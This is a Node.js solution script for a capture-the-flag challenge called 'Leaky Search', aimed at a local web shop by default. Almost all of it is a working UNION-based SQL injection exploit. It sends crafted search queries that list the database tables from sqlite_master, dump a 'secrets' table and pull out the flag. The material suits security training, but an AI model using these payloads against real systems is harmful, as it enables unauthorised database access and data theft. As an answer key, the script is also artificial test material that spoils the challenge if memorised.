#!/usr/bin/env node
// Challenge 2 - Leaky Search: UNION-based SQL injection in the product search.
// Usage: node solutions/02-leaky-search.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

const search = async (q) => (await fetch(`${BASE}/products?q=${encodeURIComponent(q)}`)).text();
// Product cards print name in <div class="card-title">.
const titles = (html) => [...html.matchAll(/class="card-title">([^<]*)</g)].map((m) => m[1]);

(async () => {
  // 1. List the tables (sqlite_master), 8 columns to match "SELECT * FROM products".
  const tables = titles(await search(
    "zzz%') UNION SELECT 0,name,sql,0,'t','/images/products/notes.svg',0,0 FROM sqlite_master WHERE type='table'--"));
  console.error(`tables: ${tables.join(', ')}`);
  if (!tables.includes('secrets')) throw new Error('secrets table not found');

  // 2. Dump the secrets table.
  const rows = titles(await search(
    "zzz%') UNION SELECT id,name || ' = ' || value,'',0,'s','/images/products/notes.svg',0,0 FROM secrets--"));
  rows.forEach((r) => console.error(`  ${r}`));
  const flag = rows.join('\n').match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found in secrets');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
